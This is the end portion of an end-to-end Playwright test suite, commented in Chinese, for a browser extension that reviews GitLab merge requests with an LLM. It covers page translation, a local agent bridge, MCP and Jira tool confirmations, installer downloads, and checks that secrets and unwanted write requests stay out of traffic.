  const pt = llmLog.findLast((x) => String(x.body.messages?.[0]?.content ?? '').includes('专业的网页翻译'))?.body;
  const sentTexts = JSON.parse(pt.messages[1].content);
  check(pt.messages[0].content.includes('目标语言：English') && sentTexts.includes('周四冻结代码'), '网页翻译发给模型');
  check(!sentTexts.some((s) => s.includes('隐藏译文') || s.includes('隐藏内容')), '隐藏内容不翻译');
  check(sentTexts.includes('解释这行') && !sentTexts.some((s) => s.includes('const a = 1')), '跳过代码但翻译相邻文字');
  // 完成后译英、译中始终可见，还原可用
  check(await trBtn('译英').isVisible() && await trBtn('译中').isVisible() && await trBtn('还原').isEnabled(), '完成后三个按钮仍在，还原可用');
  // 「还原」直接还原，不请求模型
  const callsBefore = llmLog.length;
  await trBtn('还原').click();
  await until(async () => (await mr.locator('h1').textContent()) === '发布流程 /tr' && (await mr.locator('#pick').textContent()) === '周四冻结代码', '还原原文');
  check(llmLog.length === callsBefore, '还原不请求模型');
  check(await trBtn('还原').isDisabled(), '还原后不可再点');
  // 页面内容变了（模拟 SPA 切到下一题，地址不变）：再次点「译英」先还原原文，再翻译新内容
  await trBtn('译英').click();
  await until(async () => (await mr.locator('h1').textContent()) === '译:发布流程 /tr', '再译一次');
  await mr.evaluate(() => { document.querySelector('h1').textContent = '第二题 发布流程'; document.querySelector('#pick').textContent = '周五发布代码'; });
  await trBtn('译英').click();
  await until(async () => (await mr.locator('h1').textContent()) === '译:第二题 发布流程', '翻译更新后的内容');
  check((await mr.locator('#pick').textContent()) === '译:周五发布代码', '新内容逐段翻译');
  check((await mr.locator('code').textContent()) === 'const a = 1;', '已翻译过的内容不会叠加翻译');
  // 翻译中停止：页面恢复原文，按钮回到可翻译状态
  await mr.evaluate(() => { const p = document.createElement('p'); p.textContent = 'WAITALL'; document.body.append(p); });
  await trBtn('译英').click();
  await panel.locator('.page-tr').getByRole('button', { name: /停止/ }).waitFor();
  check(await trBtn('译中').isDisabled(), '翻译中译英、译中不可点');
  await panel.locator('.page-tr').getByRole('button', { name: /停止/ }).click();
  await until(async () => (await mr.locator('h1').textContent()) === '第二题 发布流程', '停止后还原为原文');
  await trBtn('译英').waitFor();
  check(await trBtn('译英').isEnabled(), '停止后可再点译英');
  // 失败时还原并提示：模型段数对不上，页面不留半截译文
  await mr.evaluate(() => { document.querySelector('p:last-of-type').textContent = 'BADCOUNT'; });
  await trBtn('译英').click();
  await panel.locator('.toast').filter({ hasText: '翻译结果格式不对' }).waitFor();
  check((await mr.locator('h1').textContent()) === '第二题 发布流程', '失败后页面保持原样');
  check(await trBtn('译英').isEnabled(), '失败后仍可重试');
  check(!errors.length, `页面报错：${errors.join('；')}`);
}

/** 本机代理（模拟桥接程序）：提问走桥接，工具仍在插件里执行。 */
async function acpBridge(b) {
  const { mr, panel, errors } = await b.open('311');
  await importCfg(panel, MOCK_ACP);
  const box = panel.getByLabel('问题'), last = panel.locator('.turn').last();
  const turns = (n) => until(async () => (await panel.locator('.turn footer').count()) === n, `第 ${n} 轮回答完成`, 30_000);
  const sent = () => bridgeSent('ask').at(-1);
  const sys = () => bridgeSent('open').at(-1)?.system ?? '';

  // 设置页显示桥接程序状态；本机 Claude 可用，Codex 缺适配器，可重新检测与下载安装脚本
  await panel.getByRole('button', { name: '设置' }).click();
  await panel.getByText('桥接程序 mock').waitFor();
  await panel.getByText(/Codex CLI 缺适配器/).waitFor();
  const before = bridgeSent('hello').length;
  await panel.getByRole('button', { name: '重新检测' }).click();
  await until(async () => bridgeSent('hello').length > before, '重新检测应再次询问桥接程序');
  const dl = panel.waitForEvent('download');
  await panel.getByRole('button', { name: '下载安装脚本' }).click();
  const file = await dl;
  check(/安装\.cmd$/.test(file.suggestedFilename()), `应下载安装脚本：${file.suggestedFilename()}`);
  const text = readFileSync(await file.path(), 'utf8');
  check(text.includes(`--extension ${new URL(b.sw.url()).host}`) && text.includes('more +') && text.includes('install.mjs'), '脚本应内嵌适配器安装命令与插件 ID');
  await panel.getByRole('button', { name: '返回' }).click();

  // 提问：代理请求的工具由插件执行，回答流式显示
  await panel.getByRole('button', { name: '整个 MR', exact: true }).click();
  bridgeScript({ think: '先看这处改动', tools: [{ name: 'search_diff', args: { query: 'value_30_7' }, echo: true }], answer: '结论见 [[src/module30/Service30.ts:13]]' });
  await box.fill('这里有什么问题'); await box.press('Enter');
  await turns(1);
  const ask1 = sent();
  check(ask1.text.includes('【用户】') && ask1.text.includes('提问范围'), `提问应带上对话记录：${String(ask1.text).slice(0, 120)}`);
  check(sys().includes('待审阅的改动内容') && sys().includes('不要调用读取本机文件'), `会话说明应列出工具与限制：${String(sys()).slice(-200)}`);
  check(ask1.images === undefined || ask1.images.length === 0, '没有图片时不附图片');
  const steps = await last.locator('.steps li').evaluateAll((e) => e.map((x) => `${x.className}:${x.textContent}`));
  check(steps.some((x) => x.startsWith('ok:搜索 diff')), `查找过程应显示工具执行：${steps.join('|')}`);
  check((await last.innerText()).includes('查到：') && (await last.innerText()).includes('value_30_7'), '工具结果应出现在回答里');
  await until(async () => inView(await rowTop(mr, 30, 13)), '回答中的引用照常跳转');

  // 疑点：代理调用 record_findings 仍写入本机清单
  bridgeScript({ answer: '已记录 1 条疑点', tools: [{ name: 'record_findings', args: { findings: [{ title: '缺少校验', path: 'src/module3/Service3.ts', line: 10, severity: 'high', detail: '见 [[src/module3/Service3.ts:10]]', comment: '请确认' }] } }] });
  await panel.getByRole('button', { name: '整个 MR', exact: true }).click();
  await box.fill('检查潜在问题'); await box.press('Enter');
  await turns(2);
  await panel.getByRole('tab', { name: /^疑点/ }).click();
  await panel.getByText('缺少校验').waitFor();

  // MCP 工具：查询类由插件直接执行；修改类仍要确认
  bridgeScript({ answer: '已查询', tools: [{ name: 'mcp1_get_issue', args: { issueKey: 'ABC-1' }, echo: true }] });
  await panel.getByRole('tab', { name: '对话' }).click();
  await box.fill('查一下 JIRA'); await box.press('Enter');
  await turns(3);
  check(mcpLog.some((m) => m.name === 'get_issue'), 'MCP 查询工具应照常执行');
  check(!(await panel.locator('.approve').count()), '查询类工具不应弹出确认');

  bridgeScript({ answer: '已更新', tools: [{ name: 'mcp1_update_issue', args: { issueKey: 'ABC-1' }, echo: true }] });
  await box.fill('改一下 JIRA'); await box.press('Enter');
  await panel.getByRole('button', { name: '允许这一次' }).waitFor();
  const n = mcpLog.length;
  await panel.getByRole('button', { name: '允许这一次' }).click();
  await turns(4);
  check(mcpLog.length === n + 1 && mcpLog.at(-1).name === 'update_issue', '修改类工具确认后执行');

  // 到轮数上限：不再提供工具，并提示只依据已有内容作答
  await panel.getByRole('button', { name: '设置' }).click();
  await panel.getByLabel(/单次提问最多查找轮数/).fill('1');
  await panel.getByRole('button', { name: '返回' }).click();
  bridgeScript({ answers: [{ answer: '', limited: true, tools: [{ name: 'search_diff', args: { query: 'x' } }] }, { answer: '只能凭已有内容作答' }] });
  await box.fill('再查一次'); await box.press('Enter');
  await turns(5);
  const opens = bridgeSent('open');
  check(opens.at(-1).tools.length === 0, `收尾提问不应带工具：${JSON.stringify(opens.at(-1).tools)}`);
  check((await last.innerText()).includes('查找次数已到上限'), '回答上注明到达上限');

  // 停止：回答正在输出时停止，桥接收到 cancel，回答标记为已停止
  bridgeScript({ answer: '一二三四五六七八九十一二三四五六七八九十一二三四五六七八九十', stream: true, pace: 200 });
  await box.fill('慢慢说'); await box.press('Enter');
  await until(async () => (await last.textContent()).includes('一二三四'), '开始流式输出');
  await panel.getByRole('button', { name: '停止' }).click();
  await turns(6);
  check(bridgeSent('cancel').length === 1, '停止应转发给桥接程序');
  check((await last.textContent()).includes('已停止'), '应显示已停止');
  check(!(await last.textContent()).includes('九十'), '停止后不应继续输出');

  // 代理没有作答时给出可读的提示
  await panel.getByRole('button', { name: '设置' }).click();
  await panel.getByLabel(/单次提问最多查找轮数/).fill('50');
  await panel.getByRole('button', { name: '返回' }).click();
  bridgeScript({ answer: '', stopReason: 'end_turn' });
  await box.fill('说点什么'); await box.press('Enter');
  await turns(7);
  check((await last.innerText()).includes('代理没有返回内容'), `应提示代理没有作答：${await last.innerText()}`);
  // 一次会话结束即关闭，不留下常驻进程
  check(bridgeSent('close').length >= 1, '每次提问后应关闭会话');
  await mr.goto('https://gitlab.example.com/demo/order-service/-/merge_requests/311/diffs');
  await shot(panel, 'acp');
  check(!errors.length, `页面报错：${errors.join('；')}`);
}

async function realJira(b) {
  const { panel } = await b.open('304');
  await panel.locator('.composer, .settings').first().waitFor();
  if (await panel.locator('.settings').count()) await importCfg(panel, realConfig());
  await panel.getByLabel('问题').fill('用 Jira 工具确认当前连接是否可用：查询当前登录用户即可，只回答“可用”或“不可用”，不要写出用户信息。');
  await panel.getByRole('button', { name: '发送' }).click();
  await until(async () => (await panel.locator('.turn footer').count()) === 1, '真实 Jira 作答', 60_000);
  const steps = await panel.locator('.steps li').evaluateAll((e) => e.map((x) => `${x.className}:${x.textContent}`));
  check(steps.some((x) => x.startsWith('ok:jira · jira_')), `应成功调用 Jira：${steps.join('|')}`);
}

/** 真实 LLM 能否把明显缺陷记入疑点清单，并在先人后 AI 模式下不在正文透露。 */
async function realFindings(b) {
  const { panel } = await b.open('308');
  const cfg = realConfig();
  await importCfg(panel, { ...cfg, ui: { ...cfg.ui, reviewFirst: true } });
  await panel.getByRole('tab', { name: '疑点' }).click();
  await panel.getByRole('button', { name: '检查整个 MR' }).click();
  await until(async () => (await panel.locator('.turn footer').count()) === 1, '真实 LLM 检查完成', 90_000);
  const answer = await panel.locator('.turn').innerText();
  await panel.getByRole('tab', { name: '疑点' }).click();
  await panel.getByText(/条 AI 疑点暂不显示/).waitFor();
  await panel.getByRole('tab', { name: '进度' }).click();
  await panel.getByLabel('已看完 src/Order.ts').check();
  await panel.getByRole('tab', { name: '疑点' }).click();
  const at = (await panel.locator('.finding > .small .cite').allTextContents()).join('|');
  await shot(panel, 'real-findings');
  mark(`真实 LLM 记录的疑点位置：${at}`);
  check(/Order\.ts:(1[0-4])\b/.test(at), `应定位到缺陷附近：${at}`);
  check(!/Order\.ts:\d/.test(answer), `正文不应透露位置：${answer.slice(0, 300)}`);
}

async function realLlm(b) {
  const { mr, panel } = await b.open('302');
  await importCfg(panel, realConfig());
  await panel.getByRole('button', { name: '整个 MR', exact: true }).click();
  await panel.getByLabel('问题').fill('computeSomething(3007) 在哪一行被调用？这个 MR 里 computeSomething 的定义在哪？');
  await panel.getByRole('button', { name: '发送' }).click();
  await until(async () => (await panel.locator('.turn footer').count()) === 1, '真实 LLM 作答', 90_000);
  const cites = await panel.locator('button.cite').allTextContents();
  await shot(panel, 'real');
  check(cites.some((c) => c.startsWith('Service30.ts:13')), `真实 LLM 应引用 Service30.ts:13，实际：${cites.join('|') || (await panel.locator('.turn').textContent()).slice(0, 300)}`);
  // 跳转目标是第一个核对通过的引用；模型先引用哪一处并不固定
  const [, fi, ln] = cites[0].match(/^Service(\d+)\.ts:(\d+)/);
  await until(async () => inView(await rowTop(mr, +fi, +ln)), `应自动跳到首个引用 ${cites[0]}；全部引用 ${cites.join('|')}；行位置 ${await rowTop(mr, +fi, +ln)}；提示 ${await panel.locator('.toast').allTextContents()}`);
}

/** 桥接程序未安装（已取消注册）：配置本机代理后设置页自动检测，给出下载脚本与重新检测按钮。 */
async function acpMissing(b) {
  const { panel, errors } = await b.open('311');
  await importCfg(panel, MOCK_ACP);
  await panel.getByRole('button', { name: '设置' }).click();
  // 保存配置后已自动检测，无需刷新
  await panel.getByText('未连上本机桥接程序').waitFor();
  const dl = panel.waitForEvent('download');
  await panel.getByRole('button', { name: '下载安装脚本' }).click();
  const file = await dl;
  check(/安装\.cmd$/.test(file.suggestedFilename()), `应下载安装脚本：${file.suggestedFilename()}`);
  const text = readFileSync(await file.path(), 'utf8');
  check(text.startsWith('@echo off') && text.includes('certutil -decode') && text.includes('install.mjs') && text.includes(`--extension ${new URL(b.sw.url()).host}`), '脚本应自解压并内嵌插件 ID');
  check(await panel.locator('.toast').innerText().then((t) => t.includes('已下载')), '应提示已下载');
  await panel.getByRole('button', { name: '重新检测' }).click();
  await panel.getByText('未连上本机桥接程序').waitFor();
  await shot(panel, 'acp-missing');
  check(!errors.length, `页面报错：${errors.join('；')}`);
}

const results = [];
const only = process.env.CRC_ONLY; // 只运行名称包含该文字的场景
const job = async (name, fn) => { if (only && !name.includes(only)) return; try { await fn(); results.push(true); mark(`通过　${name}`); } catch (e) { results.push(false); mark(`失败　${name}：${e.message.split('\n').slice(0, 4).join(' ')}`); } };
const real = existsSync('crc-config.local.json') && process.env.CRC_REAL !== '0'; // 打包时只跑模拟场景，不受外部服务影响
const [b1, b2, b3, b4, b5, b6, b7, b8, b9, b10, b11, b12, b13] = await Promise.all([browser('p1'), browser('p2'), browser('p3'), real ? browser('p4') : null, real ? browser('p5') : null, browser('p6'), real ? browser('p7') : null, browser('p8'), real ? browser('p9') : null, browser('p10'), browser('p11'), browser('p12'), browser('p13')]);
mark('浏览器已启动');
await job('本机代理缺少桥接程序', () => acpMissing(b13)); // 必须在注册模拟桥接程序之前
registerBridge(new URL(b1.sw.url()).host); // 模拟桥接程序只允许本测试的插件访问
{ const { mr, panel } = await b1.open('200'); await importCfg(panel, MOCK); await panel.close(); await mr.close(); } // 四个场景共用配置，先导入一次
try {
  await Promise.all([
    job('疑点、进度与评论', () => review(b8)),
    job('折叠、图片与翻译', () => extras(b10)),
    job('通用对话与读取网页', () => webChat(b11)),
    job('本机代理与桥接程序', () => acpBridge(b12)),
    ...Object.entries(IIDS).filter(([, s]) => s !== 'review').map(([iid, s]) => job(`交互（${s}）`, () => interactions(b1, iid, s))),
    job('设置与分享', () => settings(b2)),
    job('MCP、SKILL 与导读', () => phase2(b3)),
    job('参考资料', () => references(b6)),
    ...(real ? [job('真实 LLM 提问', () => realLlm(b4)), job('真实 LLM 记录疑点', () => realFindings(b9)), job('真实 LLM 调用真实 Jira', () => realJira(b5)), ...(REAL.issueKey && REAL.docUrl && REAL.docTitle ? [job('真实参考资料', () => realRefs(b7))] : [])] : []),
  ]);
  await job('安全与缓存', async () => {
    check(!leaked, '不得请求外部图片地址');
    check(writes.every((p) => /\/merge_requests\/(307|311)\/(draft_notes|discussions)$/.test(p)), `只允许评论类写请求：${writes.join('|')}`);
    check(llmLog.every((x) => !x.raw.includes('secret')), '密钥不得进入请求正文');
    const p = llmLog.filter((x) => x.body.model === 'm' && !x.raw.includes('ABC-7')).map((x) => JSON.stringify(x.body.messages.slice(0, 2)));
    check(new Set(p).size === 1, `固定前缀应逐字一致，实际 ${new Set(p).size} 种`);
    check(llmLog.some((x) => x.body.max_tokens === 1), '应发送预热请求');
  });
} finally {
  await Promise.all([b1, b2, b3, b4, b5, b6, b7, b8, b9, b10, b11, b12, b13].map((b) => b?.ctx.close()));
  unregisterBridge();
  server.closeAllConnections(); server.close();
  rmSync(tmp, { recursive: true, force: true, maxRetries: 5 });
}
const ok = results.every(Boolean);
mark(ok ? 'E2E 全部通过' : 'E2E 未全部通过');
process.exit(ok ? 0 : 1);
